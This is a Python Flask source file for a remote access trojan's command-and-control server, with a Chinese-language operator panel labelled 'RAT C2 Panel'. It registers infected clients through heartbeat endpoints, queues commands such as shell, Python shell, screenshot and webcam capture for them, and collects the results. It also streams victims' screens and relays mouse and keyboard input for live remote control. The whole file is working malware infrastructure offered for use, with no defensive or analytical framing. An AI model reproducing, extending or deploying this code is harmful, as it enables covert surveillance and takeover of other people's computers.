#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import json
import time
from flask import Flask, request, jsonify, render_template_string
from flask_socketio import SocketIO, Namespace, emit, join_room, leave_room
from collections import deque
import threading

app = Flask(__name__)
app.config['SECRET_KEY'] = 'secret!'

# 强制使用 threading 模式
socketio = SocketIO(app, async_mode='threading', cors_allowed_origins="*")

# ========== 数据存储 ==========
clients = {}
pending_commands = {}
command_results = {}
BASE_URL = "http://127.0.0.1:5000/"

# ========== WebSocket 连接管理 ==========
browser_sessions = {}  # client_id -> set of sids

# ========== 事件队列（用于屏幕控制） ==========
event_queues = {}  # client_id -> deque
event_queue_lock = threading.Lock()

# ========== API 端点 ==========
@app.route('/signupdrugs', methods=['POST'])
def signup():
    data = request.get_json()
    if not data or 'id' not in data:
        return jsonify({"success": False, "error": "Missing id"}), 400
    client_id = data['id']
    now = time.time()
    clients[client_id] = {
        "last_seen": now,
        "ip": request.remote_addr,
        "first_seen": clients.get(client_id, {}).get("first_seen", now)
    }
    with event_queue_lock:
        if client_id not in event_queues:
            event_queues[client_id] = deque()
    return jsonify({"success": True, "message": "Registered"}), 200


@app.route('/heartpumb', methods=['POST'])
def poll():
    data = request.get_json()
    if not data or 'id' not in data:
        return jsonify({"success": False, "error": "Missing id"}), 400
    client_id = data['id']
    if client_id in clients:
        clients[client_id]["last_seen"] = time.time()
    if client_id in pending_commands and pending_commands[client_id]:
        cmd = pending_commands[client_id]
        pending_commands[client_id] = None
        return jsonify({"success": True, "isme": True, "cmd": cmd}), 200
    else:
        return jsonify({"success": True, "isme": False}), 200


@app.route('/response', methods=['POST'])
def response():
    data = request.get_json()
    if not data or 'id' not in data or 'head' not in data or 'body' not in data:
        return jsonify({"success": False, "error": "Missing fields"}), 400
    client_id = data['id']
    if client_id not in command_results:
        command_results[client_id] = []
    command_results[client_id].append({
        "time": time.time(),
        "head": data['head'],
        "body": data['body']
    })
    return jsonify({"success": True}), 200


@app.route('/get', methods=['GET'])
def get_base_url():
    return BASE_URL, 200


@app.route('/submit', methods=['POST'])
def submit_invalid():
    password = request.form.get('password')
    url = request.form.get('url')
    CORRECT_PASSWORD = '54188zwd'
    if password != CORRECT_PASSWORD:
        return "密钥错误", 403
    if url == 'None':
        app.logger.info(f"Received invalid report from {request.remote_addr}")
        return "已接收失效报告", 200
    else:
        global BASE_URL
        if url.startswith('http://') or url.startswith('https://'):
            BASE_URL = url
            app.logger.info(f"BASE_URL updated to {url}")
            return "网址已更新", 200
        else:
            return "无效的网址格式", 400


@app.route('/iru')
def iru():
    return 'iru'


# ========== 控制面板 API ==========
@app.route('/api/clients', methods=['GET'])
def api_clients():
    client_list = []
    now = time.time()
    for cid, info in clients.items():
        client_list.append({
            "id": cid,
            "ip": info.get("ip"),
            "first_seen": info.get("first_seen"),
            "last_seen": info.get("last_seen")
        })
    client_list.sort(key=lambda x: x.get('last_seen', 0), reverse=True)
    return jsonify({"clients": client_list})


@app.route('/api/send', methods=['POST'])
def api_send():
    data = request.get_json()
    if not data:
        return jsonify({"success": False, "error": "Invalid JSON"}), 400
    client_id = data.get('client_id')
    cmd = data.get('cmd')
    if not client_id or not cmd:
        return jsonify({"success": False, "error": "Missing client_id or cmd"}), 400
    if client_id not in clients:
        return jsonify({"success": False, "error": "Client not found"}), 404
    pending_commands[client_id] = cmd
    return jsonify({"success": True})


@app.route('/api/results', methods=['GET'])
def api_results():
    client_id = request.args.get('client_id')
    all_results = []
    if client_id:
        if client_id in command_results:
            all_results = command_results[client_id]
    else:
        for cid, res_list in command_results.items():
            for item in res_list:
                all_results.append({
                    "client_id": cid,
                    "time": item["time"],
                    "head": item["head"],
                    "body": item["body"]
                })
        all_results.sort(key=lambda x: x["time"], reverse=True)
    return jsonify({"results": all_results})


# ========== 帧上传端点 ==========
@app.route('/frame_upload', methods=['POST'])
def frame_upload():
    data = request.get_json()
    if not data or 'client_id' not in data or 'frame' not in data:
        return jsonify({"error": "Missing fields"}), 400

    client_id = data['client_id']
    frame_b64 = data['frame']

    # 广播帧给所有浏览器会话
    if client_id in browser_sessions and browser_sessions[client_id]:
        for sid in list(browser_sessions[client_id]):
            emit('frame', frame_b64, room=sid, namespace='/browser')

    # 取出该客户端的所有待处理事件（清空队列）
    events = []
    with event_queue_lock:
        if client_id in event_queues:
            q = event_queues[client_id]
            while q:
                events.append(q.popleft())

    return jsonify({"events": events}), 200


# ========== WebSocket 命名空间 ==========
class BrowserNamespace(Namespace):
    def on_connect(self):
        target_client = request.args.get('target')
        if not target_client:
            emit('error', {'message': 'Missing target client'})
            return False
        join_room(target_client)
        if target_client not in browser_sessions:
            browser_sessions[target_client] = set()
        browser_sessions[target_client].add(request.sid)
        print(f"[Browser] 连接到客户端 {target_client}, sid={request.sid}")
        return True

    def on_disconnect(self):
        for cid, sids in list(browser_sessions.items()):
            if request.sid in sids:
                sids.remove(request.sid)
                if not sids:
                    del browser_sessions[cid]
                print(f"[Browser] {request.sid} disconnected from {cid}")
                break

    def on_mouse(self, data):
        target_client = None
        for cid, sids in browser_sessions.items():
            if request.sid in sids:
                target_client = cid
                break
        if not target_client:
            return
        # 用 event_type 区分大类，data 中的 type 保留动作（move/down/up/click/scroll）
        event = {'event_type': 'mouse', **data}
        with event_queue_lock:
            if target_client not in event_queues:
                event_queues[target_client] = deque()
            event_queues[target_client].append(event)
        print(f"[Browser] Mouse event queued for {target_client}: {data}")

    def on_key(self, data):
        target_client = None
        for cid, sids in browser_sessions.items():
            if request.sid in sids:
                target_client = cid
                break
        if not target_client:
            return
        event = {'event_type': 'key', **data}
        with event_queue_lock:
            if target_client not in event_queues:
                event_queues[target_client] = deque()
            event_queues[target_client].append(event)
        print(f"[Browser] Key event queued for {target_client}: {data}")


socketio.on_namespace(BrowserNamespace('/browser'))


# ========== 屏幕控制页面（不变） ==========
SCREEN_HTML = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>远程屏幕控制</title>
    <script src="https://cdn.socket.io/4.7.2/socket.io.min.js"></script>
    <style>
        body { background: #1a1a1a; color: #0f0; font-family: monospace; margin: 0; padding: 20px; }
        #container { max-width: 100%; margin: 0 auto; text-align: center; }
        #canvasWrap { display: inline-block; border: 2px solid #0f0; background: #000; }
        canvas { display: block; width: 100%; height: auto; cursor: crosshair; }
        #status { margin: 10px 0; color: #0f0; }
        #debug {
            margin-top: 10px;
            color: #aaa;
            font-size: 12px;
            white-space: pre-wrap;
            text-align: left;
            max-height: 400px;
            min-height: 150px;
            overflow-y: auto;
            background: #111;
            padding: 10px;
            border: 1px solid #448844;
        }
        .info { color: #aaa; font-size: 12px; }
    </style>
</head>
<body>
<div id="container">
    <h2>远程屏幕控制</h2>
    <div id="status">正在连接...</div>
    <div id="canvasWrap">
        <canvas id="screenCanvas"></canvas>
    </div>
    <div class="info">鼠标/键盘事件将实时发送到被控端</div>
    <div id="debug"></div>
</div>
<script>
    const targetClient = new URLSearchParams(window.location.search).get('target') || '';
    if (!targetClient) {
        document.getElementById('status').innerHTML = '<span style="color:red;">错误: 未指定目标客户端</span>';
        throw new Error('Missing target');
    }

    const socket = io('/browser', {
        query: { target: targetClient },
        transports: ['websocket']
    });

    const canvas = document.getElementById('screenCanvas');
    const ctx = canvas.getContext('2d');
    const debugDiv = document.getElementById('debug');
    let frameCount = 0;

    function logDebug(msg) {
        debugDiv.textContent += msg + '\\n';
        debugDiv.scrollTop = debugDiv.scrollHeight;
    }

    socket.on('connect', () => {
        document.getElementById('status').innerHTML = `<span style="color:#0f0;">已连接到客户端 ${targetClient}</span>`;
        logDebug('[连接] WebSocket 已连接');
    });

    socket.on('disconnect', () => {
        document.getElementById('status').innerHTML = '<span style="color:#f00;">连接断开</span>';
        logDebug('[连接] 断开');
    });

    socket.on('error', (msg) => {
        alert('错误: ' + JSON.stringify(msg));
        logDebug('[错误] ' + JSON.stringify(msg));
    });

    socket.on('frame', (data) => {
        frameCount++;
        logDebug(`[帧] 收到第 ${frameCount} 帧, 数据长度 ${data.length}`);
        const img = new Image();
        img.onload = function() {
            canvas.width = img.width;
            canvas.height = img.height;
            ctx.drawImage(img, 0, 0);
            logDebug(`[帧] 渲染成功 (${img.width}x${img.height})`);
        };
        img.onerror = function(err) {
            logDebug(`[帧] 图片加载失败: ${err}`);
        };
        img.src = 'data:image/jpeg;base64,' + data;
    });

    function getMousePos(e) {
        const rect = canvas.getBoundingClientRect();
        const scaleX = canvas.width / rect.width;
        const scaleY = canvas.height / rect.height;
        const x = (e.clientX - rect.left) * scaleX;
        const y = (e.clientY - rect.top) * scaleY;
        return { x: Math.round(x), y: Math.round(y) };
    }

    canvas.addEventListener('mousemove', (e) => {
        const pos = getMousePos(e);
        socket.emit('mouse', { type: 'move', x: pos.x, y: pos.y });
    });

    canvas.addEventListener('mousedown', (e) => {
        const pos = getMousePos(e);
        socket.emit('mouse', { type: 'down', button: e.button, x: pos.x, y: pos.y });
    });

    canvas.addEventListener('mouseup', (e) => {
        const pos = getMousePos(e);
        socket.emit('mouse', { type: 'up', button: e.button, x: pos.x, y: pos.y });
    });

    canvas.addEventListener('wheel', (e) => {
        e.preventDefault();
        const delta = e.deltaY > 0 ? -1 : 1;
        socket.emit('mouse', { type: 'scroll', delta: delta });
    }, { passive: false });

    document.addEventListener('keydown', (e) => {
        if (e.target.tagName === 'INPUT' || e.target.tagName === 'TEXTAREA') return;
        e.preventDefault();
        socket.emit('key', { type: 'down', key: e.key, code: e.code, ctrl: e.ctrlKey, shift: e.shiftKey, alt: e.altKey });
    });

    document.addEventListener('keyup', (e) => {
        if (e.target.tagName === 'INPUT' || e.target.tagName === 'TEXTAREA') return;
        e.preventDefault();
        socket.emit('key', { type: 'up', key: e.key, code: e.code, ctrl: e.ctrlKey, shift: e.shiftKey, alt: e.altKey });
    });

    canvas.addEventListener('contextmenu', (e) => e.preventDefault());

    logDebug(`[初始化] 目标客户端: ${targetClient}`);
</script>
</body>
</html>
"""


@app.route('/sc')
def screen_control():
    return render_template_string(SCREEN_HTML)


# ========== 主页面 ==========
INDEX_HTML = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>RAT 控制面板</title>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        body { background:#0a0a0a; color:#00ff00; font-family:'Courier New',monospace; padding:20px; }
        h1,h2,h3 { color:#00ff00; text-shadow:0 0 5px #00ff00; border-bottom:1px solid #00ff00; padding-bottom:5px; margin-top:20px; }
        .container { max-width:1200px; margin:0 auto; }
        .panel { background:#111; border:1px solid #00ff00; border-radius:8px; padding:15px; margin-bottom:20px; box-shadow:0 0 10px #00ff0033; }
        table { width:100%; border-collapse:collapse; margin:10px 0; }
        th, td { border:1px solid #00ff00; padding:8px 10px; text-align:left; word-break:break-all; }
        th { background:#1a1a1a; color:#00ff00; }
        td { background:#0d0d0d; }
        .status-online { color:#00ff00; }
        .status-offline { color:#ff4444; }
        input, select, textarea, button { background:#1a1a1a; color:#00ff00; border:1px solid #00ff00; padding:8px 12px; font-family:'Courier New',monospace; font-size:14px; border-radius:4px; margin:5px 0; }
        button { cursor:pointer; transition:background 0.3s; background:#003300; font-weight:bold; }
        button:hover { background:#005500; box-shadow:0 0 10px #00ff00; }
        .cmd-area { display:flex; flex-wrap:wrap; align-items:center; gap:10px; }
        .cmd-area select, .cmd-area input { flex:1; min-width:150px; }
        .cmd-area button { flex:0 0 auto; }
        .result-box { background:#0a0a0a; padding:10px; border:1px solid #00ff00; border-radius:4px; white-space:pre-wrap; font-size:13px; line-height:1.4; height:auto; overflow:visible; }
        .result-box .head { color:#88ff88; }
        .result-box .body { color:#bbffbb; margin-left:20px; }
        .timestamp { color:#88aa88; font-size:12px; }
        .footer { margin-top:30px; color:#448844; text-align:center; border-top:1px solid #448844; padding-top:10px; }
        .btn-screen { background:#004400; border-color:#00ff00; padding:10px 20px; font-size:16px; }
        .btn-screen:hover { background:#006600; }
    </style>
</head>
<body>
<div class="container">
    <h1>远程控制面板</h1>
    <div class="panel">
        <h2>在线客户端</h2>
        <table id="clientTable">
            <thead><tr><th>ID</th><th>IP</th><th>首次上线</th><th>最后心跳</th><th>状态</th></tr></thead>
            <tbody id="clientBody"></tbody>
        </table>
        <button onclick="refreshClients()" style="margin-top:10px;">↻ 刷新</button>
        <button onclick="openScreenControl()" class="btn-screen" style="margin-left:20px;">🖥️ 屏幕控制</button>
    </div>

    <div class="panel">
        <h2>发送命令</h2>
        <div class="cmd-area">
            <select id="clientSelect"><option value="">-- 选择客户端 --</option></select>
            <input type="text" id="cmdInput" placeholder="$CMD;$HBTIME;$SCRSHOOT;$CAMSHOOT;$RENAME;$SIGNUP;$UPDATE;$PYSHELL;$LOG;$SCREENCTRL:10,800x600" style="flex:2;">
            <button onclick="sendCommand()">发送</button>
        </div>
        <div id="sendStatus" style="margin-top:8px;color:#88ff88;"></div>
    </div>

    <div class="panel">
        <h2>命令执行结果</h2>
        <div style="display:flex; gap:10px; margin-bottom:10px;">
            <select id="resultClientSelect"><option value="">-- 全部客户端 --</option></select>
            <button onclick="refreshResults()">↻ 刷新结果</button>
        </div>
        <div id="resultsContainer" class="result-box">点击刷新加载结果...</div>
    </div>

    <div class="footer">RAT C2 Panel | 终端</div>
</div>

<script>
    function formatTime(ts) { if (!ts) return '--'; const d = new Date(ts*1000); return d.toLocaleString(); }

    async function refreshClients() {
        try {
            const resp = await fetch('/api/clients');
            const data = await resp.json();
            const tbody = document.getElementById('clientBody');
            const select = document.getElementById('clientSelect');
            const resultSelect = document.getElementById('resultClientSelect');
            const oldSelected = select.value;
            const oldResultSelected = resultSelect.value;
            tbody.innerHTML = '';
            select.innerHTML = '<option value="">-- 选择客户端 --</option>';
            resultSelect.innerHTML = '<option value="">-- 全部客户端 --</option>';
            if (data.clients && data.clients.length > 0) {
                data.clients.forEach(c => {
                    const tr = document.createElement('tr');
                    const online = (Date.now()/1000 - c.last_seen) < 60;
                    tr.innerHTML = `
                        <td><strong>${c.id}</strong></td>
                        <td>${c.ip || '未知'}</td>
                        <td>${formatTime(c.first_seen)}</td>
                        <td>${formatTime(c.last_seen)}</td>
                        <td class="${online?'status-online':'status-offline'}">${online?'🟢 在线':'🔴 离线'}</td>
                    `;
                    tbody.appendChild(tr);
                    const opt = document.createElement('option');
                    opt.value = c.id;
                    opt.textContent = c.id;
                    select.appendChild(opt);
                    const opt2 = document.createElement('option');
                    opt2.value = c.id;
                    opt2.textContent = c.id;
                    resultSelect.appendChild(opt2);
                });
            } else {
                tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;color:#888;">暂无客户端</td></tr>';
            }
            if (oldSelected && select.querySelector(`option[value="${oldSelected}"]`)) select.value = oldSelected;
            if (oldResultSelected && resultSelect.querySelector(`option[value="${oldResultSelected}"]`)) resultSelect.value = oldResultSelected;
        } catch(e) { console.error(e); }
    }

    async function sendCommand() {
        const clientId = document.getElementById('clientSelect').value;
        const cmd = document.getElementById('cmdInput').value.trim();
        const status = document.getElementById('sendStatus');
        if (!clientId) { status.textContent = '⚠️ 请选择一个客户端'; return; }
        if (!cmd) { status.textContent = '⚠️ 请输入命令'; return; }
        try {
            const resp = await fetch('/api/send', {
                method: 'POST',
                headers: {'Content-Type':'application/json'},
                body: JSON.stringify({client_id: clientId, cmd: cmd})
            });
            const data = await resp.json();
            if (data.success) {
                status.textContent = `✅ 命令已发送至 ${clientId}`;
                document.getElementById('cmdInput').value = '';
                refreshClients();
            } else {
                status.textContent = `❌ 发送失败: ${data.error || '未知错误'}`;
            }
        } catch(e) { status.textContent = `❌ 网络错误: ${e.message}`; }
    }

    async function refreshResults() {
        const clientId = document.getElementById('resultClientSelect').value;
        const container = document.getElementById('resultsContainer');
        try {
            const url = clientId ? `/api/results?client_id=${encodeURIComponent(clientId)}` : '/api/results';
            const resp = await fetch(url);
            const data = await resp.json();
            if (data.results && data.results.length > 0) {
                let html = '';
                data.results.forEach(item => {
                    html += `<div class="head">[${formatTime(item.time)}] ${item.head}</div>`;
                    html += `<div class="body">${item.body}</div>`;
                    html += `<hr style="border-color:#448844;margin:6px 0;">`;
                });
                container.innerHTML = html;
            } else {
                container.innerHTML = '<span style="color:#888;">暂无结果</span>';
            }
        } catch(e) { container.innerHTML = `<span style="color:#ff4444;">加载失败: ${e.message}</span>`; }
    }

    function openScreenControl() {
        const selected = document.getElementById('clientSelect').value;
        if (!selected) { alert('请先选择一个客户端'); return; }
        window.open(`/sc?target=${encodeURIComponent(selected)}`, '_blank');
    }

    setInterval(refreshClients, 10000);
    setInterval(refreshResults, 15000);
    window.onload = function() { refreshClients(); refreshResults(); };
</script>
</body>
</html>
"""


@app.route('/')
def index():
    return render_template_string(INDEX_HTML)


if __name__ == '__main__':
    print("""
    ╔══════════════════════════════════════════════════════════╗
    ║  RAT 控制服务器已启动 (Threading 模式)                  ║
    ║  访问 http://127.0.0.1 打开控制面板                      ║
    ║  屏幕控制: HTTP 帧上传 + WebSocket 推送                 ║
    ╚══════════════════════════════════════════════════════════╝
    """)
    socketio.run(app, host='0.0.0.0', port=80, debug=False, allow_unsafe_werkzeug=True)